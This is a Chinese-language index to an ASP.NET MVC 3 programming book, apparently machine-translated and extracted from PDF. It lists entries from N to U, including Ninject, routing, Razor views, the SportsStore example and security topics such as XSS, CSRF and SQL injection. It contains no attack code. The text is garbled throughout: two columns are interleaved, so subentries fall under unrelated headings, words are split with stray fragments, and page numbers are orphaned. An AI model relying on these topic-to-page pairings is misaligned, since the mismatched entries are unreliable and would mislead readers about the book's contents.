- `presentation logic`，507
- `navigation controls`，195–212
  - 源代码，22、30
  - 分类导航菜单，201
- `MVC`（模型-视图-控制器）模式，63–88
  - 修正页码，210–212
  - `ASP.NET` 的实现，65
  - 筛选产品列表，195–198
  - 领域模型，69–74
  - 生成分类列表，203–204
  - 聚合，71–73
  - 高亮当前分类，207–209
  - 定义仓库，73–74
  - 局部视图，205–207
  - 建模示例领域，70
  - 优化 URL 方案，198–201
  - 概述，64–65
  - 以及通用语言，70–71
- `.NET` 属性，429
- `.NET Compilation` 工具，763
- `history`，63
- `.NET Framework`
  - 集成测试，87–88
  - 异步编程模式，489–490
  - 松散耦合组件，74–78
  - 安装版本 4，25–26
  - 依赖注入容器，77–78
- `.NET Framework version 4` 选项，`WebPI`，25
- `.NET Framework version` 选项，`IIS Manager` 工具
- `NullReferenceException`，439、783
- `number validation rule`，`jQuery Validation`，637
- `.NET library`，87
- `numericLinksCount` 参数，`GetHtml` 方法



.NET 线程 s, 490

526

.NET 用户选项，IIS 管理器 工具, 744

NVelocity，Java Apache Velocity 模板引擎, 499

新建 ASP.NET MVC 3 项目对话框, 304

新建项目对话框, 31

新年晚会应用示例, 42–61

■ **O**

操作方法, 44–47

添加强类型视图, 46–47

对象初始化器, 92–93

创建, 45

对象生命周期管理功能, Ninject 工具, 78

表单

对象生命周期管理, 78

创建, 47–50

对象参数, 615, 620

模型绑定, 52

对象模板, 558–560

渲染视图, 52–54

对象值, 557

验证规则, 54–58

对象关系映射 (ORM) 工具, 73, 728

模型, 43–44

对象，从中获取数据, 391

概述, 42–43

:odd 过滤器, 686

从中发送电子邮件, 59–61

OnActionExecuted 方法, 443–445, 453

下一个方法, 695–697

OnActionExecuting 方法, 442–443, 453

nextText 参数，GetHtml 方法, 526

OnAuthorization 方法, 431, 433–434, 436

NHaml，Ruby on Rails Haml 引擎, 499

OnBegin 属性, 662

Nielsen, Jakob, 382

OnComplete 属性, 662

Ninject 容器, 125–136

一键发布，通过以下方式部署应用,

应用, 137–138

790–792

绑定

OnException 方法, 438, 487

条件绑定, 135–136

OnFailure 属性, 662

绑定到派生类型, 134–135

:only-child 过滤器, 687

自绑定, 133–134

OnModelUpdated 方法, 613, 615

依赖链, 130–132

OnResultExecuted 方法, 445

项目, 128–129

OnSuccess 属性, 662, 668

指定属性和参数值, 132–

OnXXX 方法, 448, 451

133

开源，ASP.NET MVC 是, 13

Ninject 工具, 77

打开表定义, 290

NinjectController 类, 160



Opera，87

`NinjectControllerFactory` 类，137–138, 159, 163,

`option` 元素，563

176, 241, 283, 321, 323

可选参数，392

`NinjectDependencyResolver` 类 s, 323, 467, 497, 503

可选段，在路由中，342–343

`NoAsyncTimeout` 属性 ute, 488

选项，用于 Ajax, 654–658

`NoAsyncTimeout` 筛选器，455

确保优雅降级，654–656

Node.js, 9

在发出请求前提示用户，657–658

`NonAction` 选择器, 472

在请求期间提供用户反馈，656–657

`[NonAction]` 属性 ibute, 729

`Options` 对话框，318

非 Ajax 应用程序, 650

`or` 运算符，774

非空 `ImageData` 属性, 293

`Order` 属性，452–453

非持久地, 715

`Order` 值，453

非顺序索引，绑定到集合，

`OrderBy` 扩展方法, 106

587

`OrderByDescending` 方法，105–106

普通 AuthorizeAttribute 规则, 436

订单，提交，233–248

`NoStore` 参数，457

结账流程，234–238

`Notepad` 应用程序，761

完成购物车控制器, 241–245

`NotImplemented` 异常，443, 747

显示验证错误，245–246

`:not(selector)` 筛选器, 686

扩展领域模型，233

`nth-child` 筛选器，基于一的，688

实现订单处理器，238

`:nth-child(n)` 筛选器，687

接口，238–240

空值, 392

注册实现，241

`NullDisplayText`，571

摘要页面，246–248

■ 索引

ORM（对象关系映射）工具，73, 728

`PageLinks` 扩展方法, 180

`OtherStaticContent.html`，356–357

页面，修正计数，210–212

`out` 参数，391

`PageSize` 字段, 177

传出 URL，325

分页，176–188

外出，325–383

显示页面链接，178–187

绕过路由系统，357–358

HTML 辅助方法，179–182



约束，349–354

`view model`，179–182, 185

`custom constraints` 用于，353–354

改进 URLs，187–188

指定特定值，350

`PagingHelpers`, 179

使用 HTTP 方法，350–352

`PagingInfo` 类，180–181

使用正则表达式，349–350

帕洛阿尔托研究中心（Xerox PARC），63

为其创建项目，326–327

参数化查询，728

其中的自定义段变量，340–342

参数，389

自定义，368–373

操作方法

创建自定义路由处理程序，373–374

通过其接收输入，391–393

传入 URL，370–372

不可绑定参数，391

传出 URL，372–373

筛选器，149–150

默认值，334–336

对象，实例化, 392

定义，329–334

可选和必需，392

用于磁盘文件，354–357

指定默认值，392–393

可选段，342–343

指定值，132–133

传出 URL，358–368

不可绑定，391

在操作方法中，366–367

`Parameters` 集合，486

来自特定路由，367–368

`parent()` 方法，697

在视图中，359–366

`:parent` 筛选器，688

按命名空间优先排序控制器，346–349

分部类，558

其中的静态段，336–339

`Partial` 帮助器，537, 539

URL 模式，327–329

`partial` 关键字，559

可变长度路由，344–345

分部视图，191–194, 205–207, 506, 536–539

输出，生成，393–426

`PartialViewLocationFormats` 属性，504

操作结果，395–399

`PartialViewResult` 类，398

数据，414–420

`PartyInvites` 应用程序，44

错误和 HTTP 代码，421–423

`PartyInvites` 新项目，32



将数据从操作方法传递到视图，403–

`PartyInvites.Mod`els，52

408

传递数据，使用 `View Bag` 功能，120–122

重定向，409–413

在 URL 中传递值，362–364

返回文件和二进制数据, 420

`:password` 过滤器，688

通过渲染视图返回 HTML，399–403

`password` HTML 元素，HTML 辅助方法，518, 520

`Output Project` 选项，142

`Password` 属性，284, 287

`OutputCache` 过滤器，455–459

`password` 值，555, 557, 727

`OutputCacheLocation` 属性，456

`PasswordResetHelper` 类，75–76

`<outputCacheSettings>` 节点，457

`path` 属性，736, 759

`OutstandingOperations.Incr`ement 方法，485

`path` 参数，726

`path` 值 e, 726

有效载荷, 713

■ **P**

`PerformAuthenticationCheck` 方法, 433, 435

`Permanent` 属性，410

`Package Manager` 控制台，677

按属性验证消息辅助方法，611

`Package/Publish SQL` 属性选项卡，777

`Person` 类，550–551, 558–559, 561, 568, 572, 574,

`Package/Publish Web` 选项卡，776, 786

583, 586

页面编译，动态，762–763

`Person` 编辑器，575

`Page` 生命周期，6

`Person` 模型，588, 597

页面链接，显示，178–187

`Person` 对象，583–584, 586

HTML 辅助方法，179–182

`Person` 属性，584

视图模型，179–182, 185

`Person` 视图模型，544

`Page2` URL，200

`PersonId` 属性，550–553, 559, 574

`PageCompleted` 方法，490

`PersonMetadataSource`，559

■ 索引

`Person.Role` 属性，565–566

运行应用程序，168

`Physical path` 选项，IIS 管理器工具，745

设置默认路由，167–168

填充，区域，377–378

视图，165–167



### 索引条目

- `ports`，将网站绑定到，780–781
- `editing`，260–274
- `POST` 方法，在 URL 中正确使用，382
- 显示确认消息，269–271
- `POST` 参数，716
- `Edit` 操作方法，260–261
- `POST` 负载数据，714
- `Edit` 视图，261–266
- `POST` 请求，267–269，382–383
- 启用客户端验证，273–274
- `POST` 变量，220
- 处理 `POST` 请求，267–269
- `POST` 版本，293
- 模型验证，271–272
- 处理 `POST` 的 `Edit()` 方法，724
- 更新产品仓库，266–267
- `Prefix` 属性，583
- 在仓库中渲染网格，252–253
- 前缀，指定自定义，582–583
- `repository`，175–176
- `prepend('new')` 方法，697
- `Products` 类别，Web API，21
- `prependTo()` 方法，697
- `Products` 类，290
- 先决条件
- `Products` 属性，185
- 自动化测试，集成，87
- `Products` 表，174
- 领域建模
- `ProductsListViewModel` 类，182–183
- 聚合，73
- `ProductSummary` 视图，191–192
- 通用语言，70
- `ProductSummary.cshtml` 视图，220
- MVC 架构
- 配置文件数据，754–756
- 历史与优势，63
- 配置文件元素，754
- 变体，68
- `ProfileAll` 过滤器，450
- 表示逻辑，MVC 框架，507
- `ProfileProvider` 类，756
- `prev()` 方法，697
- 配置文件
- `previousText` 参数，`GetHtml` 方法，526
- 匿名，755–756
- `Price` 属性，99，105
- 与 ASP.NET 平台，设置，753
- `Price` 属性，527
- `Profiles` 提供程序，753–758
- `priceReduction` 参数，139
- 配置、读取和写入配置文件数据，
- 过程逻辑，Web Forms，507
- 754–756
- 处理，订单，238
- 自定义，756–758
- `ProcessingTime`，121
- `SqlProfileProvider` 类，753
- `ProcessMessage` 方法，149–150
- 编程，.NET 框架中的异步模式
- `ProcessOrder`，243
- 框架，489–490
- `ProcessProduct` 方法，93
- 渐进增强，626
- `Product` 数组，107



# 索引

- `<projectname>` 属性，第 318 页
- `Product` 类，第 89、99、126、139、152–153、258–259、291 页
- 项目，第 303–323 页
  - 添加控制器，第 33–36 页
  - 添加 Moq 框架，第 148 页
  - 创建新项目，第 31–36 页
  - 调试应用程序，第 310–321 页
  - 编辑并继续功能，第 317–321 页
  - 项目示例，第 310–311 页
  - `ProductApp.Tests`，第 142、148 页
  - `ProductController` 类，第 113、164、167、178、182、195 页
  - 初始框架，第 310 页
  - `Product.cs`，第 111 页
  - `Product.Price` 属性，第 94 页
  - MVC 约定，第 309–310 页
  - 为编辑并继续功能修改，第 319 页
  - 用于 Ninject 容器，第 128–129 页
  - 项目级依赖注入，第 321–323 页
  - 在 Razor 视图引擎中，第 110–114 页
  - 控制器，第 164–165 页
  - 定义控制器，第 111–113 页
  - 定义模型，第 111 页
  - 配置视图搜索位置，第 503–505 页
  - 设置默认路由，第 114 页
  - 定义代码，第 115–118 页
- `Product` 构造函数，第 93 页
- `Product` 控制器，第 114、120、176、189 页
- `Product` 项，第 116 页
- 产品列表，筛选，第 195–198 页
- `Product` 对象，第 93、95、98、100、104、178、184、196 页
- `Product` 参数，第 99–100 页
- 在 Visual Studio 中开发应用程序
  - 调试，第 310 页
- `ProductController` 类，第 113、164、167、178、182、195 页
- Microsoft Visual Studio，第 303–310 页
- Internet 和 Intranet 应用程序控制器，第 308 页
- `ProductID` 列，第 171–172 页
- 产品
  - 创建新产品，第 274–276 页
  - 删除产品，第 276–279 页
  - 显示产品图片，第 298–299 页
  - 显示产品列表，第 164–168 页
- Visual Studio 调试器，第 311–312 页
- Microsoft Visual Studio IDE，第 156–158 页
- 第 392、530 页
- 第 211、294、309–310 页
- 第 298 页



视图，113–114

`example project`，110–114

和路由，36

定义控制器，111–113

用于在 Microsoft Visual Studio IDE 中进行单元测试，

定义模型，111

139–141

设置默认路由，114

项目级依赖注入，321–323

视图，113–114

在 Ajax 请求前提示用户，657–658

HTML 编码，509–511, 716–717

属性

`Razor` `Model` 关键字，404

自动实现，89–92

`Razor` 视图，511, 673

选择性绑定，583–584

向其中添加依赖注入，502–503

`properties` 元素，754

向其中添加动态内容，505–506, 512

`Properties` 选项，`Solution Explorer` 窗口，776

渲染，500–502

属性注入，502

`RazorViewEngine` 类，504

属性验证，自定义属性，618–619

`ReadOnly` 值，`SessionStateBehavior` 枚举，

属性值，指定，132–133

479–480

`PropertyDescrip`tor 参数，615

接收，JSON 数据，670

属性级错误，608

红-绿-重构工作流，以及 `TDD`，81–87

属性级验证消息，610–611

`Redirect` 方法，396–397, 409

`propertyName` 参数，573

重定向，409–413

`PropertyName` 属性，`ModelM`etadata 类，623

到操作方法，411–413

`providerName` 属性，776

到字面 URL，409–410

提供程序，模型值，592–594

到路由系统 URL，410–411

`Publish <project name>` 选项，`Bu`ild 菜单，790

`RedirectPermanent` 方法，396

`Publish` 按钮，792

`RedirectResult` 类，40, 395–398, 409–410

`Publish method` 选项，`Publish Web` 对话框，791

`RedirectToAction` 方法，268, 366–367

`Publish` 选项，790

`RedirectToActionPermanent`，412

`Publish Web` 对话框，790–792

`RedirectToRoute` 方法，367, 411



# 索引

## R

`RedirectToRouteResult` 类，367, 398，790–792

`ReducePrices` 方法，140–141, 147

Python, 87

`ref` 参数，391

引用，158–159

References 项，142

**Q**

引用 jQuery 库，675–677

参数化查询，728

UI, 702

`Referer` 标头，725, 738

正则表达式验证规则，jQuery Validation，637

**R**

`Region` 类，522

`RegionID` 属性，523

单选按钮 HTML 元素，HTML 辅助方法，518, 520

`RegionName` 属性，523

`:radio` 过滤器，688

`RegisterArea` 方法，376

`Range` 特性，617–619

`RegisterGlobalFilters` 方法，450

范围选项，706

注册

范围验证规则，jQuery Validation，637

自定义控制器工厂，464

操作的原始 URL 情况，HTML 辅助方法，523

自定义验证提供程序，625

路由数据的原始 URL 情况，HTML 辅助方法，523

自定义视图引擎，497–499

Razor 代码块，627

实现，241

Razor 引擎，110–124, 493, 500–505

`RegisterRoutes` 方法，114, 187, 198, 333, 338, 355,

在 ASP.NET MVC 3, 15

358, 360, 376, 379

基本视图，114–124

回归测试，78

定义 Razor 代码，115–118

使用正则表达式约束路由，349

在代码块中包含多个函数，

常规文件，676

119–120

`RegularExpression` 特性，617

布局，122–124

`Release` 配置，765, 767

`ReleaseController` 方法，`IControllerFactory`

使用 View Bag 功能传递数据，120–122

接口，464

**索引**

`ReleaseView` 方法，494, 497

`Required` 值，`SessionStateBehavior` 枚举，

`Reload` 选项，Visual Studio，762

479

远程验证，642–645

`RequireHttps` 过滤器，455

`RemoteOnly` 错误模式，440



`requireSSL` 属性，736

`RemoteService` 类，482

`Reset` 按钮，685, 692

`remove()` 方法，697

`:reset` 过滤器，688

`remove` 元素，760

资源，30

`Remove` 转换，767, 770–771, 773

`Response` 对象, 395–396, 425, 475

`RemoveAll` 转换，767, 771, 773

`Response.Redirect` 方法，393

`RemoveAttributes` 转换，767, 771–772

`Response.Write` 方法，393

`removeAttr('name')` 方法，697

REST（表述性状态转移），7–8

`removeClass('myClass')` 方法，693

REST 服务，475–478

`RemoveFromCart` 方法，220

RESTful API，476–477

`RemoveLine` 方法，215

`Result` 过滤器类型，429

`Render` 方法，495–496

结果过滤器，442–448

`RenderAction` 方法，201–202

用于创建过滤器的内置类，447–448

`RenderBody` 辅助方法，533–534

`OnActionExecuted` 方法，443–445

渲染

`OnActionExecuting` 方法，442–443

子操作，540

`Result` 属性

可选节，535

`ActionExecutedContext` 类，445

Razor 视图，500–502

`ActionExecutingContext` 类，442

`RenderList`, 569

`AuthorizationContext` 类，434

`RenderPartial` 方法，193, 202

`ExceptionContext` 类，438–439

`RenderSection` 辅助方法，533–535

`ResultExecutedContext` 对象，445

`Replace` 转换，767, 772

`ResultExecutingContext` 对象, 445

仓库

结果，返回，150–151

抽象, 163

`return` 语句，101

用于领域模型，73–74

返回文件和二进制数据，直接发送文件

模拟，163–164

从磁盘, 420

产品，175–176

`Returns` 方法，151

产品，更新，266–267

`returnUrl` 参数，715–716

在其中渲染产品网格，252–253

`Reverse` 扩展方法，106

表述性状态转移（REST），7–8



# 角色枚举

### 请求验证

# 角色属性

# RequestContext 对象

# 角色类型

# RequestContext 属性，ControllerContext 类

# 基于角色的授权方法

# Role.cshtml 模板

# requestContext.HttpContext.Response 属性

# roleManager 元素

# Request.Cookies 属性

# RoleProvider 类

# Request.Form 条目

# 角色与 ASP.NET 平台

# Request.Form 属性

# Request.Form 值

# 设置角色

# 使用内置的 SqlRoleProvider

# Request.GetHttpMethodOverride 方法

# Roles 属性

# Request.Headers 属性

# 角色提供程序

# Request.HttpMethod 属性

# 自定义角色提供程序

# Request.QueryString 属性

# 管理角色提供程序

# Request.QueryString 值

# SqlRoleProvider 类

# 请求与处理管道组件

# 根实体

# Request.Url 属性

# 根路径

# Request.UrlReferrer 标头

# Route 对象

# Request.UrlReferrer 信息

# RouteBase 类

# Request.UrlReferrer 属性

# RouteBase 派生类

# Request.UserAgent 标头

# 自定义 RouteBase 条目

# Request.UserHostAddress 属性

# RouteCollection 类

# RequestVerificationToken Cookie

# RouteData 类

# Required 特性

# RouteData 属性，ControllerContext 类

# 必填验证规则

# RouteData.Route 属性

# 索引



`RouteData.Values`属性，340–341, 344, 390, 579,

`attack`，724–725

589

`defense`，725

`RouteExistingFiles`属性，355–356

防止使用防伪助手，725–727

`RouteLink`方法，206, 209, 366

伪造输入，711–713, 715

`routes`

MVC 框架，728–730

概述, 36

避免允许模型绑定更改

设置默认值，114, 167–168

敏感属性，729–730

`routes.MapRoute`，114

避免暴露操作方法

路由特定优先级化, 466

意外地，728–729

`RouteTable.Routes`属性, 327, 368, 390

会话劫持, 722–723

`RouteValueDictionary`类，372

SQL 注入，727–728

`RouteValues`对象，371

安全地使用 MVC 框架，728–729

路由系统

XSS 和 HTML 注入，715–722

ASP.NET MVC 的，11–12

JavaScript 语言字符串编码和 XSS，

自定义化, 368

720–722

URL，重定向到，410–411

Razor HTML 编码，716–717

`rowsPerPage`参数，`WebGrid`助手，525

请求验证，717–720

`rowStyle`参数，`GetHtml`方法, 526

漏洞，715–716

`RssActionResult`类, 423–424

安全代码，433

RSVP Now 链接，50, 54

安全选项，项目菜单，743

`RsvpForm`方法，45–46, 51–52, 54–55

安全部分，服务器管理器工具, 733

`RsvpForm`视图, 48, 50, 56, 58

段变量，340–342

`RsvpForm.cshtm`l, 47

段，在路由中

Ruby on Rails, 8–14

可选，342–343

`RvspForm.cshtm`l 文件, 47

静态, 336–339

段/段/段 t, 345–346

选择元素，521–523, 563

■ **S**

`Select`扩展方法, 106

`select`关键字, 104

Safari, 87

`Select`方法, 105



安全交互, 382

选定属性, 563

沙盒，jQuery, 679–682

选定的 CSS 类, 209

使用 Chrome 浏览器, 681–682

`:selected` 过滤器, 688

使用 Firefox 浏览器, 679–681

`SelectedCategory` 属性, 208

“保存选定项”选项, 文件菜单, 780

选择上下文, 684

“支架模板”选项, 46

`SelectList` 参数, 522

支架视图, 256

`SelectListItems`, 566

`ScaffoldColumn` 属性, 552–553

`SelectMany` 扩展方法, 106

模式，定义, 170–172

选择器

脚本元素, 629, 650, 662, 668, 677–680, 690

操作方法，用于支持 REST 服务,

脚本编写，跨站点。*参见* XSS

475–478

Scripts 文件夹, 306, 309, 675–676

jQuery, 683–686

搜索位置，视图, 503–505

Selenium RC 工具, 87

`SecondController` 类, 462–463, 467

自绑定, 133–134

第二人称, 583

自验证模型, 621–622

`secondVal` 变量, 316

发送电子邮件，来自“除夕派对”应用

秘密用户特定令牌, 725

示例, 59–61

节, 532–535

关注点分离，内联代码, 507–509

安全套接字层 (SSL), 22

服务器资源管理器视图，Visual Studio, 742

安全性, 711–730

服务器资源管理器窗口, 169–170, 288

管理功能的安全性, 279–289

服务器管理器工具, 23, 733

帐户控制器, 284–285

`ServerInfo` 辅助类, 531

使用过滤器应用授权, 281–282

服务器, 22–29

身份验证提供程序, 282–284

启用 Web 服务器角色, 23–24

创建视图, 285–289

安装, 25–26

表单身份验证功能, 280–281

准备部署, 781–783

CSRF, 724–727

■ 索引

在 IIS 中设置 Web 部署功能

`slideToggle()` 方法, 701

Express, 26–29



`slideUp()` 方法，702

服务器端验证，626

`slidingExpiration` 属性，735

服务 URL 选项，“发布 Web”对话框，791

`*.sln` 文件，784

服务控制面板，29

Smalltalk 项目，63

会话数据，412

智能 UI 模式，与 MVC 模式对比，66–67

会话劫持，723

SMTP（简单邮件传输协议）服务器

`Session` 对象，220

地址，78

会话状态，管理，478–480

Soccer 类别，98–99

无会话控制器，478–480

Soccer/Page2 URL，200

会话，722–723

软件，必备，安装，19–21

`SessionState` 属性，479–480

解决方案资源管理器窗口，33, 44, 128, 142, 172, 375

`SessionStateBehavior` 枚举，478–480

764, 776, 786, 790

设置为启动项目，158

解决方案，Microsoft Visual Studio IDE，156–158

设置代码块，90

源代码，MVC 框架，22

`SetAttributes` 转换，767, 771–772

源连接字符串，778

`SetInnerText(string)` 方法，`TagBuilder` 类，515

源参数，`WebGrid` 帮助器，525

`SetProperty` 方法，613, 615

Spark，499

`SetPropertyValues()` 方法，756

特定路由，来自的 URL，367–368

设置器注入，76

SportsStore 应用程序，524

`Setup` 方法，148–149

添加分页，176–188

Shared 文件夹，375

显示页面链接，178–187

`ShippingDetails` 类，229, 233, 235, 238, 243, 271

改进 URL，187–188

`ShippingDetails` 参数，242

目录管理，249–279

`Shop` 控制器，339

CRUD 控制器，250–252

`Shop/OldAction`，339

实现列表视图，255–259

布局，253–255

购物车，213–223, 228–232

添加到购物车按钮，217–218

产品，260–279



购物车摘要，230–232

在仓库中渲染产品网格，252–253

完成 `CartController` 类，241–245

定义购物车实体，213–217

`DI` 容器，159–160

实现购物车控制器，218–223

显示产品列表，164–168

从购物车中移除商品，228–229

控制器，164–165

`ShoppingCart` 类，94–96, 98, 127, 130, 134

运行应用程序，168

`ShoppingCart` 方法，132

设置默认路由，167–168

`show` 方法，701, 707

视图，165–167

`ShowForDisplay`，571

图片上传，290–299

`ShowForEdit`，571

显示产品图片，298–299

`sibilings()` 方法，697

增强领域模型，290–291

简单邮件传输协议（SMTP）服务器

扩展数据库，290

地址，78

实现 `GetImage` 操作方法，294–297

简单类型，绑定到，580

`SimpleModel` 对象，564

将图片保存到数据库，293–294

`Sinatra`，8

更新 Entity Framework 概念模型

`Single` 扩展方法，106

模型，291–292

`SingleOrDefault` 扩展方法，106

上传 UI 元素，292–293

单例选项，对象生命周期管理，78

Microsoft Visual Studio IDE 解决方案和项目

`SiteAdministrator` 角色，749

156–158

站点/应用程序选项，“发布 Web”对话框，791

模型绑定，223–224, 228

`Site.css` 文件，190, 691

导航控件，195–212

`Sites` 节点，IIS 管理器工具，781

类别导航菜单，201

`Skip` 扩展方法，106

修正页码，210–212

`SkipWhile` 扩展方法，106

筛选产品列表，195–198

滑动选项，706

生成类别列表，203–204

`slideDown()` 方法，701

高亮当前类别，207–209

`slider` 方法，706

分部视图，205–207

滑块，jQuery UI，704–708



# 索引

## A

- `账户控制器`，284–285
- `添加到购物车`按钮，217–218
- `身份验证提供程序`，282–284

## C

- `购物车摘要`，230–232

## D

- `定义购物车实体`，213–217

## E

- `Entity Framework`上下文，173–175

## F

- `表单身份验证`功能，280–281

## I

- `实现购物车控制器`，218–223

## P

- `准备数据库`，168–176
- `产品仓库`，175–176

## R

- `优化 URL 方案`，198–201
- `参考资料`，158–159
- `从中移除项目`，228–229

## S

- `保护管理功能`，279–289
- `购物车`，213–223, 228–232
- `Stadium 项目`，107–108
- `Stadium 产品`，530
- `StaffMember 实体`，476
- `StandardDiscountHelper`类，132
- `开始调试`选项，33, 36, 40, 115, 311, 314, 319
- `启动链接`，IIS 管理器工具，28
- `StartNew`方法，485
- `静态内容`，505
- `路由中的静态段`，336–339
- `StaticContent.html`文件，354
- `Status`属性，564
- `StatusCode`属性，422
- `StatusDescription`属性，423
- `停止调试`选项，33, 312
- `Stopwatch`计时器，444
- `存储过程`，728
- `StoryLink`类，417, 425
- `流`，返回内容，420–421
- `样式化内容`，188–194
- `字符串参数`，145
- `String`模板，564
- `字符串值`，557, 559
- `string.IsNullOrEmpty`方法，604
- `StringLength`特性，617, 631
- `字符串`
- `提交订单`，233–248
- `结账流程`，234–238

## W

- `stackoverflow.com`网站，30
- `向其中添加数据`，172–173
- `定义架构`，170–172
- `使用筛选器应用授权`，281–282
- `创建视图`，285–289
- `添加 CSS 规则`，190–191
- `在布局中定义公共内容`，189–190
- `分部视图`，191–194
- `启动`，160–164



完成购物车控制器，241–245

编码，JavaScript 语言与 XSS，720–722

显示验证错误，245–246

HTML，编码，509–511

扩展领域模型，233

强类型输入辅助方法，519–521

实现订单处理器，238

强类型视图

接口，238–240

用于新年晚会应用示例，46–47

注册实现，241

分部视图，537–539

摘要页面，246–248

结构化查询语言。*参见* SQL

SportsStore 数据库，157, 172

Style 参数，Column 方法，527

SportsStore 项目，280

样式设置

SportsStore 网站，IIS 管理器工具，784

复选框，606

SportsStore.Domain 项目，157, 159, 162, 213, 233,

内容，188–194

239, 263–264, 290–291

添加 CSS 规则，190–191

SportsStore.edmx 文件，291

在布局中定义公共内容，189–190

SportsStore.UnitTests，157–159

分部视图，191–194

SportsStore.WebUI 文件夹，157, 159, 182

子类，10

SportsStore.WebUI 项目，158, 160, 164, 176, 189,

提交按钮，653, 660, 671

206, 220, 241, 282, 284

:submit 过滤器，688

SQL（结构化查询语言）

submit 方法，698–699

注入，727–728

提交 RSVP 按钮，51, 54

服务器，手动准备，741–742

Sum 扩展方法，106

Server Express，使用 SqlMembershipProvider

Sum 方法，108

类与，741

摘要，购物车，230–232

SQL Server 2008 R2 Management Studio Express，

Summary 方法，230

安装，22

摘要页面，246–248

SQL Server Express 2008 R2 选项，WebPI，25

Summit 类，674

SqlDependency 参数，457

summitTable 类，691

SqlMembershipProvider 类，740–741, 750, 753

*.suo 文件，784



`SqlProfileProvider` 类，753–754

`.svn` 文件夹，784

`SqlRoleProvider` 类，749–750, 753

`System.Activator` 类，463, 595

方括号语法，429

`System.ComponentModel` 命名空间，553

`src` 属性，629

`System.ComponentModel.Data`Annotations，54，233,

SSL（安全套接字层），22

264，571

■ 索引

`System.ComponentModel.TypeDescriptor` 类，559,

将模型元数据与，550–559

580

应用于伙伴类，558–559

`System.Console` 类，89

通过其控制可见性，550–553

`System.Data.Enti`ty.DbContext，174

用于数据值，554–556

`System.Diagnosti`cs 命名空间，444

用于标签，553–554

`System.Exception` 值，`ExceptionType` 属性，440

选择显示模板，556–558

`System.InvalidOperationException` 类，83

使用 `ViewData.TemplateInfo` 属性，568–569

`System.IO.Stream` 对象，418，420–421

`TemplateHint`，571

`System.LINQ` 命名空间，105

`TemplateInfo` 对象，569

`System.Net.Mime.MediaTypeNames` 类，414

`TemplateInfo` 属性，568

`System.Net.Web`Request 类，489

`TermsAccepted` 属性，618，649，667

`System.Reflection.MethodBase`，470

测试类别，157

`System.TimeoutException` 类，487

测试夹具，Visual Studio，78

`system.web` 文件，766

测试菜单，Visual Studio，80

`System.Web.Mvc` Controller 类，385

测试项目部分，157

`System.Web.Mvc.ActionDescripto`r，434

测试结果窗口，80，146

`System.Web.Mvc.AsyncController` 类，483

可测试性，ASP.NET MVC，11

`System.Web.Mvc.Async.IAsyncController` 接口，

`TestClass` 属性，80, 143, 146

482

测试驱动开发 (TDD)，78–81，87

`System.Web.Mvc.Controller` 类，33, 35，65, 137, 387,

`TestIncomingRouteResult` 方法，332

391，470

测试

`System.Web.Mvc.ControllerConte`xt 类，391

集成测试，87

`System.Web.Mvc.DefaultControllerFac`tory，137

针对分区，535



`System.Web.Mvc.DependencyResolver` 类，321

`TestInitialize` 特性，152

`System.Web.Mvc.WebViewPage` 类，511

`TestMethod` 特性，80, 143, 146

`System.Web.Routing` 程序集，326

`TestRouteFail` 方法，333, 352

`System.Web.Routing` 设施，12

`TestRouteMatch` 方法，332–333, 341, 352

`System.Web.WebPages` 程序集，515

文本区域 HTML 元素，HTML 帮助器，520

文本块，118

文本框 HTML 元素，HTML 帮助器，520

**T**

文本数据，返回，414–415

文本元素，118

表格元素，691

`:text` 筛选器，688

`tableStyle` 参数，`GetHtml` 方法，526

文本 HTML 元素，HTML 帮助器，518

`TagBuilder` 类，515

文本方法，694

`TagBuilder.SetInnerText` 方法，516

文本值，555, 557

`Take` 方法，105–106

文本区域元素，556

`TakeWhile` 扩展方法，106

text/plain，414

`targetFramework` 特性，772

`TextWriter` 对象，502

任务并行库 (TPL)，484–485

`TextWriter` 参数，495–496

`Task.Factory.StartNew` 方法，486

感谢视图，54, 56–57, 59–60

tbody 元素，653

`<name>` 字段是必填项错误，613

TDD（测试驱动开发），78–81, 87

`ThemeRoller` 工具，702

Telnet 客户端，控制面板，713

值 `<value>` 对于 `<name>` 无效错误，613

telnet 程序，713

第三方视图引擎，499

`TempData` 消息，271

`Thread.Sleep` 方法，482

`TempData` 属性，390, 412–413

三层模式，与 MVC 模式对比，67–68

模板菜单，201

时间值，555

模板选项，111

`Time.cshtml` 视图，540

模板化视图帮助器

`timeout` 特性，735

与复杂类型参数，559–560

超时管理，487–488

自定义显示模板，565

标题元素，123

自定义编辑器模板，561–564

`Title` 属性，122

通用模板，565–566

`To` 方法，129



`passing additional metadata to template`，第 569–570 页

`ToArray` 扩展方法，106、109

替换内置模板，第 566–567 页

`ToDictionary` 扩展方法，106

设置由此生成的 HTML 样式，第 548–549 页

`toggle` 方法，683, 700–701

■ 索引

`toggleClass('myClass')` 方法，693

下划线字符，ID 属性，684

`ToList` 扩展方法，106

统一资源定位符。*参见* URLs

工具，125–153

单元测试，78, 153。*另请参阅* TDD

Microsoft Visual Studio IDE，使用其进行单元测试，

使用 Microsoft Visual Studio IDE，138–147

138–147

实现功能，147

Moq 框架，148–153

项目，139–141

添加到项目，148

单元测试，141–146

模拟对象，148–151

使用 Moq 框架，151

使用其进行单元测试，151–153

单元测试工具，7

使用其进行验证，153

`UnitTest1.cs` 类，157

Ninject 容器，125–136

通用选择器（`*`），688

应用，137–138

非侵入式 Ajax。*参见* AJAX

绑定，133–136

非侵入式客户端验证，626

依赖链，130–132

`UnobtrusiveJavaScriptEnabled` 参数，650, 654

项目，128–129

不安全交互，382

指定属性和参数值，

从数据库更新模型，292

132–133

更新向导对话框，292

`ToSelf` 方法，134

`UpdateModel` 方法，588–590, 596

`ToString("c")` 方法，167

`UpdateProduct` 方法，139, 148, 153

`TotalPrices` 方法，94, 99

`UpdateTargetId` 属性，652–653

TPL（任务并行库），484–485

上传

`Transform` 属性，767

文件，使用模型绑定接收，591–592

转换，准备 `Web.config` 文件，764–

图像，290–299

776

显示产品图像，298–299

配置元素，768–771

增强领域模型，290–291



# U

- `setting` 和 `removing attributes`，771–772
- `extending database`，290
- `transformation structure`，766–767
- `implementing GetImage action method`，294–
- `transient option`，对象生命周期管理，78
- 297
- `try...catch block`，60
- `saving images to database`，293–294
- `TryUpdateModel method`，591
- `updating Entity Framework conceptual model`，291–2
- `type attribute`，686
- `type forwarding feature`，515
- `upload UI elements`，292–293
- `type inference`，自动，101
- `Url property`，398, 410, 652
- `TypeConverter class`，581
- `url validation rule`，jQuery Validation，637–638
- 类型
  - 自定义集合，绑定到，586–587
  - 复杂类型，绑定到，581–584
  - 简单类型，绑定到，580
- `Url.Action method`，188, 200, 365, 656
- `UrlHelper class`，373
